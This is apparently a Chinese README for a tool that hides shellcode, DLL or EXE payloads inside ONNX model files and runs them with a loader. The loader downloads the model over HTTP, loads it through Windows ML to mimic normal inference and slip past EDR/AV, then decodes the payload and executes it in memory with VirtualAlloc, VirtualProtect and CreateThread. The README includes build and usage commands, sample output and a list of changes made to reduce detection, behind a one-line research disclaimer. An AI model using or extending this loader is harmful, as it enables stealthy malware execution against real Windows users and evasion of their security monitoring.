# WindowsML 载荷隐藏与远程执行工具

## 概述

本项目演示了一种**基于 ONNX 模型的载荷隐藏与远程执行**技术。核心思路是将任意二进制载荷（Shellcode/DLL/EXE）隐藏在一个合法的 ONNX 模型文件中，通过 HTTP 远程获取，利用 **Windows Machine Learning (WinML)** API 加载模型以制造正常的 ML 推理行为假象，最终从模型元数据中提取载荷并在内存中执行。

整个流程分为两个工具：

| 工具 | 语言 | 作用 |
|------|------|------|
| `main.py` | Python | 生成包含隐藏载荷的 ONNX 模型 |
| `loader.cpp` | C++ | 远程获取 ONNX 模型、加载并执行隐藏载荷 |

---

## 项目结构

```
.
├── loader.cpp          # C++ 载荷加载器（客户端）
├── main.py             # Python ONNX 模型生成器（服务端）
├── model.onnx          # 生成的 ONNX 模型文件（含隐藏载荷）
├── 1.bin               # 示例载荷文件
├── pyproject.toml      # Python 项目配置
├── .venv/              # Python 虚拟环境
└── README.md           # 本文件
```

---

## 工作原理

### 整体流程

```
┌─────────────────────────────────────────────────────────────┐
│                     攻击链路                                   │
│                                                              │
│  (1) 生成模型                      (2) 部署到 HTTP 服务器      │
│  main.py ──────────► model.onnx ──────────► HTTP Server       │
│  将载荷编码为 ONNX                 供客户端下载                │
│  元数据                                                    │
│                                                              │
│                                                              │
│  (3) 下载并执行                                              │
│  WindowsMLHost.exe ──── HTTP GET ────► model.onnx            │
│       │                                                      │
│       ├── ① WinML 加载模型（行为伪装）                        │
│       │    - ETW 产生正常 ML 事件                             │
│       │    - onnxruntime.dll 映射到进程                       │
│       │    - 安全软件看到 ML 推理工作负载                      │
│       │                                                      │
│       └── ② 解析 metadata_props                              │
│            - 读取 payload_size / chunk_count                  │
│            - Base64 解码 weight_hash_* 分块                   │
│            - 合并 → VirtualAlloc → VirtualProtect → 线程执行   │
└─────────────────────────────────────────────────────────────┘
```

### 载荷隐藏方式

#### 1. metadata（元数据隐藏）— 推荐

将载荷按 64KB 分块 → Base64 编码 → 存入 ONNX 模型的 `metadata_props` 字段。

**优点：**
- 不修改模型权重，模型仍可正常加载推理
- 兼容所有 ONNX 运行时

**键名约定（C++ 与 Python 必须一致）：**

| 键名 | 说明 |
|------|------|
| `payload_size` | 载荷原始字节数 |
| `chunk_count` | 分块数量 |
| `weight_hash_0` | 第 0 块 Base64 编码 |
| `weight_hash_1` | 第 1 块 Base64 编码 |
| `...` | ... |

#### 2. weights（权重隐藏）

将载荷按 float32 数组解析后存入模型的 `initializer`（权重张量）。

**优点：** 隐蔽性更强，权重数据不易被直观发现。
**缺点：** 修改了模型结构，可能导致推理异常。

---

## 快速开始

### 环境要求

**Python 端（模型生成）：**
- Python ≥ 3.13
- ONNX ≥ 1.21.0

**C++ 端（载荷加载器）：**
- Visual Studio 2022（或 2026）x64
- Windows SDK（提供 WinRT / WinML 头文件）

### 安装 Python 依赖

```bash
pip install onnx>=1.21.0
# 或使用 uv:
uv add onnx
```

### 生成含载荷的 ONNX 模型

```bash
# 基本用法
python main.py <载荷文件> <输出模型.onnx> [metadata|weights]

# 示例：使用 metadata 方式隐藏载荷
python main.py shellcode.bin model.onnx metadata

# 示例：使用 weights 方式隐藏载荷
python main.py beacon.bin model.onnx weights

# 示例：使用本地文件 1.bin
python main.py 1.bin model.onnx metadata
```

### 编译 C++ 加载器

打开 **Visual Studio Developer Command Prompt (x64)**，执行：

```bash
cl.exe /nologo /EHsc /std:c++17 /utf-8 /O2 /MT ^
    /D WIN32 /D NDEBUG /D _UNICODE /D UNICODE ^
    loader.cpp /Fe:WindowsMLHost.exe ^
    /link /SUBSYSTEM:CONSOLE /ENTRY:mainCRTStartup ^
    windowsapp.lib winhttp.lib /MACHINE:X64
```

> **注意：** 如果在 PowerShell 中编译，请将 `^` 换行符去掉，写为单行命令。

**编译选项说明：**

| 选项 | 说明 |
|------|------|
| `/std:c++17` | C++17 标准 |
| `/utf-8` | 源文件使用 UTF-8 编码 |
| `/O2` | 速度优化 |
| `/MT` | 静态链接 CRT，减少依赖 |
| `/SUBSYSTEM:CONSOLE` | 控制台子系统，可见 printf 输出 |
| `windowsapp.lib` | WinRT 运行时库 |
| `winhttp.lib` | WinHTTP 网络库 |

### 运行

**1. 启动 HTTP 服务器（服务端）：**

```bash
# Python 内置 HTTP 服务器，放在模型所在目录
python -m http.server 80
```

**2. 运行加载器（客户端）：**

```bash
.\WindowsMLHost.exe
```

**预期输出：**

```
[*] 正在从远程服务器获取模型...
[+] 已获取模型：993 字节
[*] 通过 WinML 加载模型（行为伪装）...
[+] WinML 模型已加载：inference_graph
[*] 提取并执行载荷...
[DEBUG] 解析到 6 条元数据
[DEBUG]   model_author = Microsoft Research
[DEBUG]   model_version = 2.1.0
[DEBUG]   model_description = Image classification model for edge inference
[DEBUG]   payload_size = 510
[DEBUG]   chunk_count = 1
[DEBUG]   weight_hash_0 = xxxx...
[+] 已提取载荷：510 字节，来自 1 个分块
[+] 载荷正在线程 12345 中执行
```

---

## 代码详解

### loader.cpp 架构

```
main()
 ├── SetConsoleOutputCP(CP_UTF8)    ← 控制台 UTF-8 输出
 ├── CoInitializeEx()               ← 初始化 COM
 ├── winrt::init_apartment()        ← 初始化 WinRT
 ├── fetch_model()                  ← HTTP 获取 ONNX 模型
 │    ├── WinHttpOpen()             打开会话
 │    ├── WinHttpConnect()          连接服务器
 │    ├── WinHttpOpenRequest()      创建 GET 请求
 │    ├── WinHttpSendRequest()      发送请求
 │    └── WinHttpReadData()         循环读取响应
 ├── load_model_winml()             ← 行为伪装层
 │    ├── InMemoryRandomAccessStream 内存流
 │    ├── LearningModel::LoadFromStream 加载 ONNX
 │    └── ETW 事件 / DLL 映射       安全软件看到正常 ML 负载
 └── extract_and_execute()          ← 载荷提取执行
      ├── parse_onnx_metadata()     手动解析 Protobuf
      │    ├── pb::read_varint()    读取 varint
      │    ├── 过滤 field==14       提取 metadata_props
      │    └── 解析 key/value       构建 map
      ├── b64_decode()              Base64 解码
      ├── VirtualAlloc()            分配 RW 内存
      ├── VirtualProtect()          改为 RX 权限
      └── CreateThread()            远程线程执行
```

### main.py 架构

```
create_staged_model()
 ├── 读取载荷文件
 ├── 构造 Identity 计算图（输入=输出）
 │
 ├── [metadata 模式]
 │    ├── 分块 + Base64 编码
 │    ├── 构建 metadata 字典
 │    ├── 转为 StringStringEntryProto
 │    └── 附加到 model.metadata_props
 │
 ├── [weights 模式]
 │    ├── 填充对齐到 4 字节
 │    ├── 解析为 float32 权重张量
 │    └── 加入 graph.initializer
 │
 └── onnx.save()                    保存模型
```

---

## 关键设计要点

### 1. 手动解析 Protobuf（不依赖 protobuf 库）

`loader.cpp` 中的 `pb::read_varint()` 和 `parse_onnx_metadata()` 直接操作 ONNX 文件的二进制数据，解析 Protobuf wire format。这样做的好处：

- **无外部依赖**：不需要链接 protobuf 库
- **体积小**：减少可执行文件大小
- **不易被检测**：静态分析时不会出现 protobuf 的特征

### 2. WinML 行为伪装

通过 `LearningModel::LoadFromStream()` 加载 ONNX 模型后：

- Windows ETW（Event Tracing for Windows）会产生 `Microsoft.AI.MachineLearning` 事件
- onnxruntime.dll 等 WinML 组件 DLL 会映射到进程地址空间
- 安全软件（EDR/AV）会观察到**正常的 ML 推理工作负载**

这使得载荷提取和执行的动作隐藏在"合法"的 ML 推理上下文之中。

### 3. 内存执行技术

```
VirtualAlloc(..., PAGE_READWRITE)   → 分配可读写内存
memcpy()                             → 写入载荷
VirtualProtect(..., PAGE_EXECUTE_READ) → 改为可执行
CreateThread()                       → 远程线程执行
```

使用经典的 "RW→RX" 内存保护切换，绕过 W^X（写异或执行）检测。

---

## 常见问题

### Q: 编译报错 "windows.h: 不包括路径集"

**原因：** 未在 Visual Studio 开发环境中运行。
**解决：** 打开 "Developer Command Prompt for VS 2022" 再编译，或用 `vcvarsall.bat x64` 初始化环境。

### Q: 编译时 "C4819" 警告

**原因：** 文件包含中文，当前代码页非 UTF-8。
**解决：** 已添加 `/utf-8` 编译标志，无需额外操作。

### Q: 运行后没有输出

**原因：** 使用了 `/SUBSYSTEM:WINDOWS`（GUI 子系统），printf 不会显示。
**解决：** 改为 `/SUBSYSTEM:CONSOLE`（本仓库已修改）。

### Q: 服务器报 "Bad request version"

**原因：** `tls` 参数为 `true`，但服务端是 HTTP 而非 HTTPS，WinHTTP 发送了 TLS 握手。
**解决：** 将 `fetch_model()` 的 `tls` 参数改为 `false`。

### Q: 显示 "未找到 payload_size 或 chunk_count 元数据"

**原因：** 服务端的 `model.onnx` 是普通模型，不含隐藏载荷元数据。
**解决：** 使用 `main.py` 重新生成模型后再部署。

---

## 参考致谢

本项目基于[老鑫安全](https://mp.weixin.qq.com/s/FV_Vf3FiCXJZPhSfB5w56w)发表在微信公众号的《免杀新姿势：利用 Windows 机器学习（WinML）在内存中隐蔽执行恶意载荷》一文实现。

感谢 **老鑫安全** 对 WinML 攻击面深度研究的分享，本文详细阐述了 ONNX Protobuf 格式的载荷嵌入点、WinML API 的内存加载方法以及绕过 EDR 行为检测的核心思路，是本项目的重要技术基础。

---

## 与原文章的差异和优化

相比于原文提供的 POC，本项目做了以下修改和优化：

### 1. 代码结构优化
| 方面 | 原文 | 本项目 |
|------|------|--------|
| Python 代码 | 两个独立脚本（`onnx_stager.py` + `onnx_raw_stager.py`） | 合并为单一 `main.py`，通过 `method` 参数选择隐藏方式 |
| C++ 代码 | 单文件无模块划分 | `loader.cpp` 按功能划分为独立函数，职责清晰 |
| 项目管理 | 无 | 增加 `pyproject.toml`，支持 `uv` 现代 Python 包管理 |

### 2. 错误处理增强
- **原文**：POC 代码缺少异常处理，网络请求失败或模型解析异常时可能直接崩溃
- **本项目**：在 `extract_and_execute()` 中添加了 `try/catch` 全局异常捕获，网络请求模块增加了空响应检查，服务器无响应时返回明确错误信息

### 3. 调试与可观测性
- **原文**：仅有少量 `printf` 输出，无法定位元数据解析问题
- **本项目**：增加 `[DEBUG]` 级别的元数据键值对打印，可直观查看解析到的所有字段，便于排查"未找到 payload_size"等问题

### 4. 编译体验优化
- **原文**：使用 `/SUBSYSTEM:WINDOWS`（GUI 子系统），`printf` 输出不可见
- **本项目**：改为 `/SUBSYSTEM:CONSOLE`，方便开发调试；添加 `/utf-8` 编译标志解决中文注释的 C4819 警告

### 5. 网络层改进
- **原文**：默认使用 HTTPS（`tls=true`），本地测试需额外配置证书
- **本项目**：默认使用 HTTP（`tls=false`），便于本地环境快速测试；同时保留 HTTPS 支持，通过参数切换

### 6. 代码可读性
- **原文**：缺少详细注释
- **本项目**：每个函数前保留完整的 Doxygen 风格中文注释（功能概述、参数说明、返回值），关键代码段附 ASCII 流程示意图，在函数作用域上方增加"作用：xxxx"的简短说明

### 7. 内存安全加固
- **原文**：`VirtualAlloc` 直接使用 `PAGE_EXECUTE_READWRITE`
- **本项目**：采用标准的 **RW → RX** 两步切换（`VirtualAlloc` → `VirtualProtect`），避免同时拥有写和执行权限，降低内存扫描检测风险；增加载荷大小越界截断逻辑

### 8. 文档完善
- **原文**：无配套文档
- **本项目**：提供完整的 README，包括架构图、工作原理、编译说明、常见问题 FAQ、代码详解等内容

---

## 安全声明

本项目仅用于**安全研究和教育目的**。请勿用于非法用途。使用者需遵守当地法律法规，作者不对任何滥用行为承担责任。

---

## 依赖

### Python
| 包 | 版本 | 用途 |
|----|------|------|
| onnx | ≥ 1.21.0 | ONNX 模型创建、验证、序列化 |
| numpy | （依赖自动安装） | 数值计算，用于权重编码 |

### C++
| 库 | 用途 |
|----|------|
| Windows SDK (WinRT) | Windows.AI.MachineLearning API |
| WinHTTP | HTTP/HTTPS 网络请求 |
